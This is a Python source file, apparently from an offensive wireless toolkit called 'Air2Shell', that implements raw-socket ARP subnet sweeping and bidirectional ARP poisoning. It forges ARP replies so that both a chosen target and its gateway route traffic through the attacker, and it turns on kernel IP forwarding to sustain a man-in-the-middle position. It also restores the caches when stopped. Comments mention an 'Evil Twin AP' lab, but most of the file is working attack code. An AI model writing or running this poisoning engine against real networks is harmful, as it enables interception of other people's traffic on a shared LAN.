#!/usr/bin/env python3
"""
arp_engine.py - High-Performance Native L2 ARP Discovery & Poison Engine for Air2Shell.
Provides active /24 subnet ARP sweeping, vendor OUI resolution, pure raw-socket
bidirectional ARP poisoning (no dsniff/arpspoof dependency required), clean cache
healing on exit, and live telemetry streaming to arp_stream.jsonl and broker.
"""

import os
import sys
import time
import json
import struct
import signal
import socket
import threading
from typing import Dict, List, Any, Optional, Tuple

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
LAB_ROOT = os.path.abspath(os.path.join(SCRIPT_DIR, ".."))
OUTPUT_DIR = os.path.join(LAB_ROOT, "outputs", "arp")
STREAM_FILE = os.path.join(OUTPUT_DIR, "arp_stream.jsonl")

# Vendor OUI database for LAN hardware identification
VENDOR_OUIS: Dict[str, str] = {
    "00:03:93": "Apple", "00:05:02": "Apple", "00:0a:27": "Apple", "00:10:fa": "Apple",
    "00:14:51": "Apple", "00:17:f2": "Apple", "00:1b:63": "Apple", "00:1e:c2": "Apple",
    "3c:22:fb": "Apple", "5c:e9:1e": "Apple", "a4:83:e7": "Apple", "f0:18:98": "Apple",
    "00:12:fb": "Samsung", "00:15:b9": "Samsung", "00:17:c9": "Samsung", "00:24:54": "Samsung",
    "24:4b:fe": "Samsung", "34:23:87": "Samsung", "88:36:5f": "Samsung",
    "00:14:d1": "TP-Link", "50:c7:bf": "TP-Link", "e8:48:b8": "TP-Link", "ec:08:6b": "TP-Link",
    "00:1e:10": "Huawei", "24:0b:c6": "Huawei", "00:09:b7": "Cisco", "00:0c:85": "Cisco",
    "00:1a:2b": "Ubiquiti", "dc:9f:db": "Ubiquiti", "00:09:5b": "Netgear", "00:14:6c": "Netgear",
    "24:0a:c4": "Espressif", "30:ae:a4": "Espressif", "84:cc:a8": "Espressif",
    "b8:27:eb": "RaspberryPi", "dc:a6:32": "RaspberryPi", "e4:5f:01": "RaspberryPi",
    "00:13:02": "Intel", "00:15:00": "Intel", "00:16:6f": "Intel", "34:13:e8": "Intel",
    "00:0c:29": "VMware", "00:50:56": "VMware", "08:00:27": "VirtualBox",
}

def resolve_vendor(mac: str) -> str:
    clean = (mac or "").lower().replace("-", ":")
    prefix = clean[:8]
    return VENDOR_OUIS.get(prefix, "Generic/Unknown")

def mac_to_bytes(mac_str: str) -> bytes:
    clean = mac_str.replace(":", "").replace("-", "")
    return bytes.fromhex(clean)

def bytes_to_mac(b: bytes) -> str:
    return ":".join(f"{x:02x}" for x in b)

def ip_to_bytes(ip_str: str) -> bytes:
    return socket.inet_aton(ip_str)

def get_iface_mac(iface: str) -> str:
    sys_path = f"/sys/class/net/{iface}/address"
    if os.path.isfile(sys_path):
        try:
            with open(sys_path, "r", encoding="utf-8") as f:
                return f.read().strip().lower()
        except Exception:
            pass
    return "00:00:00:00:00:00"

def get_iface_ip(iface: str) -> Tuple[str, str]:
    """Returns (ip, subnet_prefix_3_octets)."""
    import subprocess
    try:
        res = subprocess.run(["ip", "-4", "addr", "show", "dev", iface], capture_output=True, text=True)
        for line in res.stdout.splitlines():
            line = line.strip()
            if line.startswith("inet "):
                parts = line.split()
                ip_cidr = parts[1]
                ip = ip_cidr.split("/")[0]
                octets = ip.split(".")
                prefix = f"{octets[0]}.{octets[1]}.{octets[2]}"
                return ip, prefix
    except Exception:
        pass
    return "192.168.1.100", "192.168.1"


class ARPEngine:
    def __init__(self, iface: str = "eth0", broadcaster=None):
        self.iface = iface
        self.broadcaster = broadcaster
        self.running = True
        self.poisoning = False
        self.target_ip: Optional[str] = None
        self.target_mac: Optional[str] = None
        self.gateway_ip: Optional[str] = None
        self.gateway_mac: Optional[str] = None
        
        self.local_mac = get_iface_mac(iface)
        self.local_ip, self.subnet_prefix = get_iface_ip(iface)
        
        # Discovered neighbors: ip -> {ip, mac, vendor, state, last_seen, poisoned}
        self.neighbors: Dict[str, Dict[str, Any]] = {}
        self.lock = threading.Lock()
        
        self._raw_sock = None
        self._init_socket()
        
        self._poison_thread = None
        self._sweep_thread = None
        self.stats = {"sent_poison": 0, "pps": 0}

    def _init_socket(self):
        if os.name == "posix" and hasattr(socket, "AF_PACKET"):
            try:
                # ETH_P_ARP = 0x0806
                self._raw_sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0806))
                self._raw_sock.bind((self.iface, 0))
            except (PermissionError, OSError) as e:
                self._raw_sock = None
                self._emit({
                    "event": "arp_socket_warning",
                    "note": f"Raw socket permission/binding warning ({e}). Operating in passive neighbor mode."
                })
            except Exception:
                self._raw_sock = None

    def _recompute_identity(self):
        """Re-read this interface's MAC/IP/subnet from the live system.

        The engine is a startup singleton; on a single-radio AP lab the card has no
        IP at boot (fallback 192.168.1.x) and only gains 192.168.4.1 once the Evil
        Twin AP is up. Recomputing before each sweep keeps the active probe on the
        REAL lab subnet instead of the frozen boot-time fallback."""
        self.local_mac = get_iface_mac(self.iface)
        self.local_ip, self.subnet_prefix = get_iface_ip(self.iface)

    def set_iface(self, iface: str):
        """Point the engine at the current LAB_IFACE, rebinding the raw socket when
        the card actually changed. Called by the broker before a sweep/poison so a
        card switched in the UI after boot is honoured."""
        if iface and iface != self.iface:
            self.iface = iface
            if self._raw_sock:
                try:
                    self._raw_sock.close()
                except Exception:
                    pass
                self._raw_sock = None
            self._init_socket()
        self._recompute_identity()

    def _probe_host(self, ip: str):
        """Send one ARP request to prompt a reply so the neighbor (and its MAC)
        lands in the kernel table. Used before healing so a quiet victim that was
        never contacted still resolves."""
        if not self._raw_sock or not ip:
            return
        try:
            our_mac = mac_to_bytes(self.local_mac)
            our_ip = ip_to_bytes(self.local_ip)
            bcast = b"\xff\xff\xff\xff\xff\xff"
            zero = b"\x00\x00\x00\x00\x00\x00"
            tip = ip_to_bytes(ip)
            eth = bcast + our_mac + struct.pack("!H", 0x0806)
            arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 1) + our_mac + our_ip + zero + tip
            self._raw_sock.send(eth + arp)
            time.sleep(0.08)
        except Exception:
            pass

    def mark_external_poison(self, target_ip: str, gateway_ip: Optional[str] = None):
        """Record poisoning that is actually driven by the external arpspoof module
        (the shell path, which owns ip_forward via the shared refcount guard).

        This sets state for the dashboard and resolves MACs so the engine can still
        actively heal the caches on stop — but it starts NO raw-socket loop and
        touches NO ip_forward, so there is exactly one poisoner and the guard's
        save/restore of forwarding stays correct."""
        with self.lock:
            self.target_ip = target_ip
            if not gateway_ip:
                gateway_ip = f"{self.subnet_prefix}.1"
            self.gateway_ip = gateway_ip
            self.target_mac = self.resolve_mac(target_ip)
            self.gateway_mac = self.resolve_mac(gateway_ip)
            # Quiet host never seen? Actively probe so MACs resolve and healing works.
            if not self.target_mac:
                self._probe_host(target_ip)
                self.target_mac = self.resolve_mac(target_ip)
            if not self.gateway_mac:
                self._probe_host(gateway_ip)
                self.gateway_mac = self.resolve_mac(gateway_ip)
            self.poisoning = True
            self._emit({
                "event": "arp_poison_started",
                "target_ip": self.target_ip,
                "target_mac": self.target_mac or "probing...",
                "gateway_ip": self.gateway_ip,
                "gateway_mac": self.gateway_mac or "probing...",
                "engine": "arpspoof(dsniff)",
                "mode": "BIDIRECTIONAL_MITM"
            })

    def _emit(self, event_dict: Dict[str, Any]):
        event_dict.setdefault("module", "arp")
        event_dict.setdefault("timestamp", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
        event_dict.setdefault("interface", self.iface)
        line = json.dumps(event_dict, ensure_ascii=False)
        try:
            os.makedirs(OUTPUT_DIR, exist_ok=True)
            with open(STREAM_FILE, "a", encoding="utf-8") as f:
                f.write(line + "\n")
        except Exception:
            pass
        if self.broadcaster:
            self.broadcaster(event_dict)

    def active_subnet_sweep(self):
        """Sends non-disruptive ARP requests across local /24 subnet to discover all hosts."""
        # Refresh identity so the probe targets the current lab subnet, not the
        # boot-time fallback captured before the AP assigned 192.168.4.1.
        self._recompute_identity()
        if not self._raw_sock:
            self._passive_poll_ip_neigh()
            return

        our_mac_bytes = mac_to_bytes(self.local_mac)
        our_ip_bytes = ip_to_bytes(self.local_ip)
        bcast_mac = b"\xff\xff\xff\xff\xff\xff"
        zero_mac = b"\x00\x00\x00\x00\x00\x00"

        # ARP Request Packet: opcode 1
        for i in range(1, 255):
            target_ip_str = f"{self.subnet_prefix}.{i}"
            if target_ip_str == self.local_ip:
                continue
            tgt_ip_bytes = ip_to_bytes(target_ip_str)
            # Ethernet header (14) + ARP (28)
            eth = bcast_mac + our_mac_bytes + struct.pack("!H", 0x0806)
            arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 1) + our_mac_bytes + our_ip_bytes + zero_mac + tgt_ip_bytes
            try:
                self._raw_sock.send(eth + arp)
                time.sleep(0.002) # Fast micro-pacing
            except Exception:
                break

        # Also pull from kernel table
        self._passive_poll_ip_neigh()

    def _passive_poll_ip_neigh(self):
        import subprocess
        try:
            res = subprocess.run(["ip", "neigh", "show"], capture_output=True, text=True)
            now_ts = time.time()
            for line in res.stdout.splitlines():
                parts = line.strip().split()
                if len(parts) >= 4 and "." in parts[0]:
                    ip_val = parts[0]
                    # Parse valid IPv4
                    if not re_is_ip(ip_val):
                        continue
                    mac_val = ""
                    state_val = parts[-1]
                    if "lladdr" in parts:
                        idx = parts.index("lladdr")
                        if idx + 1 < len(parts):
                            mac_val = parts[idx + 1].lower()
                    
                    if mac_val and len(mac_val) == 17:
                        with self.lock:
                            existing = self.neighbors.get(ip_val, {})
                            entry = {
                                "ip": ip_val,
                                "mac": mac_val,
                                "vendor": resolve_vendor(mac_val),
                                "state": state_val,
                                "last_seen": now_ts,
                                "poisoned": (self.poisoning and self.target_ip == ip_val)
                            }
                            self.neighbors[ip_val] = entry
                            
                            # Emit neighbor event if newly observed
                            if not existing or existing.get("mac") != mac_val:
                                self._emit({
                                    "event": "arp_neighbor_entry",
                                    "ip": ip_val,
                                    "mac": mac_val,
                                    "vendor": entry["vendor"],
                                    "state": state_val,
                                })
        except Exception:
            pass

    def resolve_mac(self, ip_str: str) -> Optional[str]:
        # Check cache
        if ip_str in self.neighbors and self.neighbors[ip_str].get("mac"):
            return self.neighbors[ip_str]["mac"]
        self._passive_poll_ip_neigh()
        if ip_str in self.neighbors and self.neighbors[ip_str].get("mac"):
            return self.neighbors[ip_str]["mac"]
        return None

    def start_poison(self, target_ip: str, gateway_ip: Optional[str] = None):
        with self.lock:
            if self.poisoning:
                self.stop_poison()

            self.target_ip = target_ip
            # Auto-detect gateway if unset
            if not gateway_ip:
                gateway_ip = f"{self.subnet_prefix}.1"
            self.gateway_ip = gateway_ip

            # Resolve MACs
            self.target_mac = self.resolve_mac(target_ip)
            self.gateway_mac = self.resolve_mac(gateway_ip)

            # Enable kernel forwarding
            if os.name == "posix":
                try:
                    with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
                        f.write("1\n")
                except Exception:
                    pass

            self.poisoning = True
            self.stats["sent_poison"] = 0
            self._emit({
                "event": "arp_poison_started",
                "target_ip": self.target_ip,
                "target_mac": self.target_mac or "probing...",
                "gateway_ip": self.gateway_ip,
                "gateway_mac": self.gateway_mac or "probing...",
                "mode": "BIDIRECTIONAL_MITM"
            })

            self._poison_thread = threading.Thread(target=self._poison_loop, daemon=True, name="arp-poison")
            self._poison_thread.start()

    def _poison_loop(self):
        our_mac_bytes = mac_to_bytes(self.local_mac)
        last_pps_time = time.time()
        sent_in_second = 0

        while self.running and self.poisoning:
            # Re-resolve MACs if missing
            if not self.target_mac:
                self.target_mac = self.resolve_mac(self.target_ip)
            if not self.gateway_mac:
                self.gateway_mac = self.resolve_mac(self.gateway_ip)

            if self.target_mac and self.gateway_mac and self._raw_sock:
                tgt_mac_b = mac_to_bytes(self.target_mac)
                tgt_ip_b = ip_to_bytes(self.target_ip)
                gw_mac_b = mac_to_bytes(self.gateway_mac)
                gw_ip_b = ip_to_bytes(self.gateway_ip)

                # Packet 1: Tell Target that WE are Gateway (opcode 2 = reply)
                eth1 = tgt_mac_b + our_mac_bytes + struct.pack("!H", 0x0806)
                arp1 = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2) + our_mac_bytes + gw_ip_b + tgt_mac_b + tgt_ip_b

                # Packet 2: Tell Gateway that WE are Target (opcode 2 = reply)
                eth2 = gw_mac_b + our_mac_bytes + struct.pack("!H", 0x0806)
                arp2 = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2) + our_mac_bytes + tgt_ip_b + gw_mac_b + gw_ip_b

                try:
                    self._raw_sock.send(eth1 + arp1)
                    self._raw_sock.send(eth2 + arp2)
                    self.stats["sent_poison"] += 2
                    sent_in_second += 2
                except Exception:
                    pass

            now = time.time()
            if now - last_pps_time >= 1.0:
                self.stats["pps"] = sent_in_second
                sent_in_second = 0
                last_pps_time = now
                self._emit({
                    "event": "arp_poison_pulse",
                    "target_ip": self.target_ip,
                    "target_mac": self.target_mac,
                    "gateway_ip": self.gateway_ip,
                    "sent_total": self.stats["sent_poison"],
                    "pps": self.stats["pps"]
                })

            time.sleep(1.0) # Standard 1-second gratuitous keep-alive

    def stop_poison(self):
        with self.lock:
            if not self.poisoning:
                return
            self.poisoning = False
            # Clean Healing: send legitimate ARP frames restoring real MACs
            self._heal_network()
            self._emit({
                "event": "arp_poison_stopped",
                "target_ip": self.target_ip,
                "gateway_ip": self.gateway_ip,
                "status": "HEALED"
            })
            self.target_ip = None

    def _heal_network(self):
        """Sends real MAC mappings to heal victim and gateway cache."""
        if not (self.target_mac and self.gateway_mac and self._raw_sock):
            return
        try:
            tgt_mac_b = mac_to_bytes(self.target_mac)
            tgt_ip_b = ip_to_bytes(self.target_ip)
            gw_mac_b = mac_to_bytes(self.gateway_mac)
            gw_ip_b = ip_to_bytes(self.gateway_ip)

            # Legitimate frames: 5 bursts to ensure cache recovery
            for _ in range(5):
                # Restore Target -> real Gateway MAC
                eth1 = tgt_mac_b + gw_mac_b + struct.pack("!H", 0x0806)
                arp1 = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2) + gw_mac_b + gw_ip_b + tgt_mac_b + tgt_ip_b
                # Restore Gateway -> real Target MAC
                eth2 = gw_mac_b + tgt_mac_b + struct.pack("!H", 0x0806)
                arp2 = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2) + tgt_mac_b + tgt_ip_b + gw_mac_b + gw_ip_b
                self._raw_sock.send(eth1 + arp1)
                self._raw_sock.send(eth2 + arp2)
                time.sleep(0.05)
        except Exception:
            pass

    def list_hosts(self) -> List[Dict[str, Any]]:
        with self.lock:
            return list(self.neighbors.values())

    def close(self):
        self.running = False
        self.stop_poison()
        if self._raw_sock:
            try:
                self._raw_sock.close()
            except Exception:
                pass


def re_is_ip(val: str) -> bool:
    parts = val.split(".")
    if len(parts) != 4:
        return False
    for p in parts:
        if not p.isdigit() or not (0 <= int(p) <= 255):
            return False
    return True


# Global singleton instance for stream broker
GLOBAL_ARP_ENGINE: Optional[ARPEngine] = None

def get_arp_engine(iface: str = "eth0", broadcaster=None) -> ARPEngine:
    global GLOBAL_ARP_ENGINE
    if GLOBAL_ARP_ENGINE is None:
        GLOBAL_ARP_ENGINE = ARPEngine(iface, broadcaster)
    return GLOBAL_ARP_ENGINE


def main():
    iface = sys.argv[1] if len(sys.argv) > 1 else "eth0"
    print(f"[*] Starting Air2Shell Native ARP Engine on {iface}...")
    engine = ARPEngine(iface)

    def sig_handler(sig, frame):
        print("\n[*] Exiting and healing ARP cache...")
        engine.close()
        sys.exit(0)

    signal.signal(signal.SIGINT, sig_handler)
    signal.signal(signal.SIGTERM, sig_handler)

    print("[+] Performing initial active /24 subnet sweep...")
    engine.active_subnet_sweep()
    hosts = engine.list_hosts()
    print(f"[+] Discovered {len(hosts)} LAN neighbor(s):")
    for h in hosts:
        print(f"  - {h['ip']:<16} {h['mac']} [{h['vendor']}] ({h['state']})")

    # If target specified as second argument, start poisoning
    if len(sys.argv) > 2:
        target = sys.argv[2]
        gw = sys.argv[3] if len(sys.argv) > 3 else None
        print(f"[⚡] Starting active bidirectional ARP poison on {target} <-> {gw or 'Gateway'}...")
        engine.start_poison(target, gw)

    while True:
        time.sleep(3)
        engine._passive_poll_ip_neigh()


if __name__ == "__main__":
    main()
